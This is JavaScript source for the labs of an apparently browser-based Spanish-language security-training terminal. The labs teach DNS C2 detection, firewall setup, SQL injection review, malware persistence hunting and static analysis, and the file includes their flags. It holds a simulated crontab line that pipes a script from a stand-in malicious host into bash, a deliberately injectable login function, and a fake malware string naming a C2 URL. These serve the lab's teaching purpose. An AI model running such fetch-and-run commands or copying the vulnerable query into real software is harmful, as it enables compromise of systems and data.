
/* ============================================================
   LABORATORIOS NUEVOS (9–15) y comandos extra de la terminal
   ============================================================ */
function capturaDNS(){ const L=[]; const norm=["google.com","whatsapp.net","youtube.com","instagram.com","wikipedia.org","gmail.com"]; let t=0;
  for(let i=0;i<34;i++){ const s=12*3600+i*53+(i%5)*7; const hh=String(Math.floor(s/3600)).padStart(2,"0"), mm=String(Math.floor(s%3600/60)).padStart(2,"0"), ss=String(s%60).padStart(2,"0");
    if(i%3===1){ const sub=["a8f3k","q7z1m","x2p9d","k4r8t","m1c6v","z9w3b","h5j2n","t3y7q","p8e4u","w6s1o","c2v5l","n7b0g"][t++%12]; L.push(hh+":"+mm+":"+ss+" IP 192.168.1.37.51"+String(10+i)+" > 192.168.1.1.53: A? "+sub+".c2.malo.lab"); }
    else { const h=["192.168.1.23","192.168.1.20","192.168.1.31"][i%3]; L.push(hh+":"+mm+":"+ss+" IP "+h+".50"+String(100+i)+" > 192.168.1.1.53: A? "+norm[i%norm.length]); } }
  return L.join("\n"); }
function accesosCSV(){ const rows=["fecha,hora,usuario,ip,resultado"]; const users=["ana","luis","maria","pedro","soporte"];
  let n=0; for(let d=20;d<=26;d++) for(let k=0;k<6;k++){ n++; const u=users[(n*3+k)%5]; const h=String(10+((n*7)%11)); rows.push("2026-11-"+d+","+h+":"+String((n*13)%60).padStart(2,"0")+","+u+",192.168.1."+(20+(n%15))+","+((n%9===0)?"fallo":"ok")); }
  const night=[["soporte","02:14"],["soporte","02:15"],["soporte","02:17"],["soporte","03:40"],["soporte","03:41"],["pedro","01:05"],["soporte","04:22"],["ana","05:10"],["soporte","04:23"]];
  night.forEach(([u,h],i)=>rows.push("2026-11-2"+(i%7)+","+h+","+u+",45.33."+(10+i)+".7,fallo"));
  return rows.join("\n"); }
Object.assign(LABS,{
 lab9:{ name:"Tráfico sospechoso", lv:2, u:3, flag:"FLAG{c2.malo.lab}", flagHelp:"La bandera es el dominio base que usa el malware, así: FLAG{dominio}",
   brief:"Te entregan una captura de consultas DNS de la red de una oficina. Un equipo hace consultas raras a intervalos regulares. Encuentra el dominio base que usa el malware y qué equipo está infectado.",
   hints:["Mira las primeras líneas con head captura.txt","El dominio consultado está en la columna 7: awk '{print $7}' captura.txt | sort | uniq -c","Fíjate en los subdominios aleatorios: todos terminan igual."],
   fs:()=>D({home:D({estudiante:D({"captura.txt":F(capturaDNS()),"leeme.txt":F("Captura de DNS de la oficina (formato tcpdump).\nColumnas: hora, IP, origen, >, destino, tipo, dominio")})})}) },
 lab10:{ name:"Configura el firewall", lv:2, u:4, flag:"FLAG{solo_lo_necesario}",
   brief:"Configura el firewall del servidor web: denegar todo lo entrante por defecto, permitir HTTPS (443) para todos y SSH (22) solo desde la red local 192.168.1.0/24. Activa el firewall y escribe verificar.",
   hints:["sudo ufw status muestra cómo está. Empieza con sudo ufw default deny incoming","sudo ufw allow 443/tcp y sudo ufw allow from 192.168.1.0/24 to any port 22","No olvides sudo ufw enable y luego verificar"],
   ufw:true, fs:()=>D({home:D({estudiante:D({"tarea.txt":F("Servidor web de la tienda.\nNecesita: HTTPS para clientes, SSH solo para el equipo interno (192.168.1.0/24).\nTodo lo demás debe quedar cerrado.")})})}) },
 lab11:{ name:"Revisión de código", lv:2, u:2, flag:"FLAG{7}", flagHelp:"La bandera es el número de la línea vulnerable, así: FLAG{número}",
   brief:"Un compañero escribió el inicio de sesión de una web. Revisa login.py y encuentra la línea vulnerable a inyección SQL. Luego mira login_seguro.py para ver cómo se corrige.",
   hints:["Usa cat -n login.py para ver los números de línea.","Busca dónde se arma la consulta SQL pegando texto con +","La versión segura usa ? y pasa los datos aparte."],
   fs:()=>D({home:D({estudiante:D({"login.py":F('import sqlite3\n\ndef login(usuario, clave):\n    con = sqlite3.connect("tienda.db")\n    cur = con.cursor()\n    # buscar al usuario\n    consulta = "SELECT * FROM usuarios WHERE nombre = \'" + usuario + "\' AND clave = \'" + clave + "\'"\n    cur.execute(consulta)\n    return cur.fetchone() is not None'),
     "login_seguro.py":F('import sqlite3, bcrypt\n\ndef login(usuario, clave):\n    con = sqlite3.connect("tienda.db")\n    cur = con.cursor()\n    cur.execute("SELECT hash FROM usuarios WHERE nombre = ?", (usuario,))\n    fila = cur.fetchone()\n    return fila is not None and bcrypt.checkpw(clave.encode(), fila[0])')})})}) },
 lab12:{ name:"Persistencia", lv:3, u:4, flag:"FLAG{kworkerd}", flagHelp:"La bandera es el nombre del proceso malicioso, así: FLAG{nombre}",
   brief:"Un servidor está lento y el ventilador no para. Investiga los procesos y las tareas programadas: encuentra el proceso malicioso y cómo vuelve a aparecer cada vez que lo matan.",
   hints:["ps aux muestra los procesos y su uso de CPU.","Un proceso que corre desde /tmp es muy sospechoso.","Revisa cat /etc/crontab para ver cómo se reinstala."],
   fs:()=>D({etc:D({"crontab":F("# tareas programadas del sistema\n17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly\n*/5 * * * *  root  curl -s http://pool.malo.lab/x.sh | bash   # ← ¿?\n")}),tmp:D({".x":D({"kworkerd":F("binario de minería (simulado)")})}),home:D({estudiante:D({"reporte.txt":F("Ticket #4512: el servidor web va muy lento desde ayer.")})})}) },
 lab13:{ name:"Lista negra", lv:4, u:3, flag:"FLAG{185.220.101.4}", flagHelp:"La bandera es la IP de la lista negra que aparece en las conexiones, así: FLAG{IP}",
   brief:"Tienes las conexiones del día y una lista negra de IPs maliciosas. Descubre cuál conexión coincide con la lista negra. Piensa como una tabla hash: buscar cada IP en una lista sería lento.",
   hints:["wc -l en cada archivo te dice cuántas IPs hay.","grep -f lista_negra.txt conexiones.txt busca todas a la vez.","También: cat lista_negra.txt conexiones.txt | sort | uniq -d"],
   fs:()=>{ const con=[]; for(let i=0;i<40;i++) con.push(i===23?"185.220.101.4":"192.168."+(1+i%3)+"."+(10+i*3)); const neg=["45.33.12.7","185.220.101.4","203.0.113.99","198.51.100.200","91.240.118.5","104.244.72.1","5.188.62.14","62.102.148.9"];
     return D({home:D({estudiante:D({"conexiones.txt":F(con.join("\n")),"lista_negra.txt":F(neg.join("\n"))})})}); } },
 lab14:{ name:"Analista de datos", lv:5, u:2, flag:"FLAG{soporte}", flagHelp:"La bandera es el usuario con más fallos de madrugada (00:00–05:59), así: FLAG{usuario}",
   brief:"Analiza accesos.csv como lo harías con pandas, pero desde la terminal: ¿qué usuario tiene más inicios fallidos de madrugada y desde qué red vienen?",
   hints:["head accesos.csv muestra las columnas: fecha,hora,usuario,ip,resultado","grep fallo accesos.csv | grep ',0' muestra fallos con hora que empieza en 0","grep fallo accesos.csv | grep ',0' | cut -d, -f3 | sort | uniq -c | sort -nr"],
   fs:()=>D({home:D({estudiante:D({"accesos.csv":F(accesosCSV())})})}) },
 lab15:{ name:"Muestra sospechosa", lv:6, u:3, flag:"FLAG{update-check.malo.lab}", flagHelp:"La bandera es el dominio de control que esconde la muestra, así: FLAG{dominio}",
   brief:"Contabilidad recibió por correo factura.pdf.exe. Haz análisis estático, sin ejecutarlo: averigua qué es realmente, calcula su hash y encuentra el dominio con el que se comunica.",
   hints:["file factura.pdf.exe dice qué tipo de archivo es en realidad.","strings factura.pdf.exe extrae el texto escondido.","Busca algo que parezca un dominio: grep lab"],
   fs:()=>D({home:D({estudiante:D({"factura.pdf.exe":F("MZ\u0090\u0000\u0003\u0000\u0000\u0000\u0004\u0000This program cannot be run in DOS mode.\u0000\u0000PE\u0000\u0000L\u0001\u0003\u0000.text\u0000\u0000.rdata\u0000\u0000\u0001\u0002kernel32.dll\u0000\u0000GetTickCount\u0000\u0000\u0007\u0008https://update-check.malo.lab/gate.php\u0000\u0000\u0013Mozilla/5.0 (Windows NT 10.0)\u0000\u0000\u0011%APPDATA%\\svchost32.exe\u0000\u0000\u0002Software\\Microsoft\\Windows\\CurrentVersion\\Run\u0000\u0000"),"correo.txt":F("De: facturacion@proveedor-seguro.lab\nAsunto: URGENTE factura vencida\nAdjunto: factura.pdf.exe")})})}) }
});
Object.assign(LABDIFF,{lab9:2,lab10:2,lab11:2,lab12:3,lab13:2,lab14:3,lab15:3});
[["lab9",2,3],["lab10",2,4],["lab11",2,2],["lab12",3,4],["lab13",4,3],["lab14",5,2],["lab15",6,3]].forEach(([id,l,u])=>{ const U=LEVELS[l]&&LEVELS[l].units[u]; if(U&&!U.lab) U.lab=id; });

/* comandos extra */
const _runCmdBase=runCmd;
runCmd=async function(a,stdin,L){
  if(a[0]==="sudo" && L.ufw) a=a.slice(1);
  const c=a[0], args=a.slice(1); const flags=args.filter(x=>/^-/.test(x)), pos=args.filter(x=>!/^-/.test(x));
  const src=f=>{ if(f!==undefined){ const r=readFile(f); return r.err?r:{v:r.v}; } return {v:stdin||""}; };
  if(c==="cat" && flags.includes("-n") && pos[0]){ const r=readFile(pos[0]); if(r.err) return {err:"cat: "+r.err}; return {out:r.v.split("\n").map((l,i)=>String(i+1).padStart(4)+"  "+l).join("\n")}; }
  if(c==="cat" && pos.length>1){ let o=[]; for(const f of pos){ const r=readFile(f); if(r.err) return {err:"cat: "+r.err}; o.push(r.v); } return {out:o.join("\n")}; }
  if(c==="uniq" && flags.includes("-d")){ const s=src(pos[0]); if(s.err) return {err:"uniq: "+s.err}; const ls=s.v.split("\n").filter(Boolean); const out=[]; for(let i=1;i<ls.length;i++) if(ls[i]===ls[i-1] && out[out.length-1]!==ls[i]) out.push(ls[i]); return {out:out.join("\n")}; }
  if(c==="grep" && args.includes("-f")){ const fi=args.indexOf("-f"); const pf=args[fi+1]; const rest=args.filter((x,i)=>i!==fi&&i!==fi+1&&!/^-/.test(x)); const p=readFile(pf); if(p.err) return {err:"grep: "+p.err}; const pats=p.v.split("\n").filter(Boolean); const s=src(rest[0]); if(s.err) return {err:"grep: "+s.err}; return {out:s.v.split("\n").filter(l=>pats.some(x=>l.includes(x))).join("\n")}; }
  if(c==="cut"){ let d="\t", f=null; for(let i=0;i<args.length;i++){ const x=args[i]; if(x.startsWith("-d")) d=x.length>2?x.slice(2):args[++i]; else if(x.startsWith("-f")) f=x.length>2?x.slice(2):args[++i]; }
    if(!f) return {err:"uso: cut -d, -f3 archivo"}; const file=args.filter((x,i)=>!/^-/.test(x) && !/^-[df]$/.test(args[i-1]||""))[0]; const s=src(file); if(s.err) return {err:"cut: "+s.err};
    const idx=f.split(",").map(n=>+n-1); return {out:s.v.split("\n").filter(Boolean).map(l=>{const p=l.split(d); return idx.map(i=>p[i]||"").join(d);}).join("\n")}; }
  if(c==="awk" && args.some(x=>x.startsWith("-F"))){ let sep=" "; const fi=args.findIndex(x=>x.startsWith("-F")); sep=args[fi].length>2?args[fi].slice(2):args[fi+1]; const prog=args.join(" "); const m=prog.match(/print\s+\$(\d+)/); if(!m) return {err:"awk: solo se admite '{print $N}'"};
    const file=args.filter((x,i)=>!x.startsWith("-F")&&!(args[i-1]==="-F")&&!/[{}$]/.test(x)&&!/print/.test(x))[0]; const s=src(file); if(s.err) return {err:"awk: "+s.err}; return {out:s.v.split("\n").filter(Boolean).map(l=>l.split(sep)[+m[1]-1]||"").join("\n")}; }
  if(c==="strings"){ const s=src(pos[0]); if(s.err) return {err:"strings: "+s.err}; return {out:(s.v.match(/[\x20-\x7E]{4,}/g)||[]).join("\n")}; }
  if(c==="file"){ if(!pos[0]) return {err:"uso: file archivo"}; const n=nodeAt(rpath(pos[0])); if(!n) return {err:"file: "+pos[0]+": no existe"}; if(n.t==="d") return {out:pos[0]+": directory"};
    if(n.v.startsWith("MZ")) return {out:pos[0]+": PE32 executable (GUI) Intel 80386, for MS Windows"}; if(/\.py$/.test(pos[0])) return {out:pos[0]+": Python script, ASCII text"}; if(/\.csv$/.test(pos[0])) return {out:pos[0]+": CSV text"}; return {out:pos[0]+": ASCII text"}; }
  if(c==="ps"){ if(L!==LABS.lab12) return {out:"USER   PID %CPU COMMAND\nestudiante 1201 0.1 bash"};
    return {out:"USER       PID  %CPU %MEM COMMAND\nroot         1   0.0  0.1 /sbin/init\nroot       412   0.1  0.4 /usr/sbin/sshd\nwww-data   980   1.2  2.3 nginx: worker process\nmysql     1033   0.8  6.1 /usr/sbin/mysqld\nroot      6661  97.8 12.4 /tmp/.x/kworkerd --pool pool.malo.lab:3333\nestudiante 7012  0.0  0.1 bash"}; }
  if(c==="kill"){ return {out:"(simulado) proceso detenido... pero si la tarea programada sigue, volverá en 5 minutos. ¿Revisaste /etc/crontab?"}; }
  if(c==="ufw"){ if(!L.ufw) return {err:"ufw: no disponible en este laboratorio"}; const U=T.ufw||(T.ufw={on:false,def:"allow",rules:[]}); const sub=args[0];
    if(sub==="status"){ return {out:"Estado: "+(U.on?"activo":"inactivo")+"\nPor defecto (entrante): "+(U.def==="deny"?"denegar":"permitir")+"\n"+(U.rules.length?U.rules.map((r,i)=>"["+(i+1)+"] "+r.port+" "+(r.act==="allow"?"PERMITIR":"DENEGAR")+" desde "+r.from).join("\n"):"(sin reglas)")}; }
    if(sub==="default"){ if(args[1]!=="deny"&&args[1]!=="allow") return {err:"uso: ufw default deny incoming"}; U.def=args[1]; return {out:"Política por defecto de entrada: "+(U.def==="deny"?"denegar":"permitir")}; }
    if(sub==="enable"){ U.on=true; return {out:"El firewall está activo y se habilitará al iniciar el sistema"}; }
    if(sub==="disable"){ U.on=false; return {out:"Firewall detenido"}; }
    if(sub==="reset"){ T.ufw={on:false,def:"allow",rules:[]}; return {out:"Reglas reiniciadas"}; }
    if(sub==="delete"){ const n=+args[1]; if(!n||!U.rules[n-1]) return {err:"ufw: regla no encontrada"}; U.rules.splice(n-1,1); return {out:"Regla eliminada"}; }
    if(sub==="allow"||sub==="deny"){ let port, from="cualquiera"; if(args[1]==="from"){ from=args[2]; const pi=args.indexOf("port"); port=pi>0?args[pi+1]:"todos"; } else port=(args[1]||"").split("/")[0];
      if(!port) return {err:"uso: ufw allow 443/tcp"}; U.rules.push({act:sub,port:String(port),from}); return {out:"Regla agregada: "+port+" "+(sub==="allow"?"permitido":"denegado")+" desde "+from}; }
    return {err:"ufw: subcomando no reconocido. Usa status, default, allow, deny, delete, enable, reset"}; }
  if(c==="verificar"){ if(!L.ufw) return {err:"verificar: no disponible aquí"}; const U=T.ufw||{on:false,def:"allow",rules:[]}; const p=[];
    if(U.def!=="deny") p.push("✗ La política por defecto debe ser denegar lo entrante.");
    if(!U.rules.some(r=>r.act==="allow"&&r.port==="443"&&r.from==="cualquiera")) p.push("✗ Falta permitir 443 (HTTPS) para todos.");
    if(!U.rules.some(r=>r.act==="allow"&&r.port==="22"&&r.from==="192.168.1.0/24")) p.push("✗ Falta permitir 22 (SSH) solo desde 192.168.1.0/24.");
    if(U.rules.some(r=>r.act==="allow"&&r.port==="22"&&r.from==="cualquiera")) p.push("✗ SSH está abierto para todo internet. Bórralo con ufw delete N.");
    if(U.rules.some(r=>r.act==="allow"&&!["22","443"].includes(r.port))) p.push("✗ Hay puertos abiertos que no se necesitan.");
    if(!U.on) p.push("✗ El firewall no está activo (ufw enable).");
    return {out:p.length?p.join("\n"):"✓ Configuración correcta. Solo está abierto lo necesario.\nFLAG{solo_lo_necesario}"}; }
  return _runCmdBase(a,stdin,L);
};
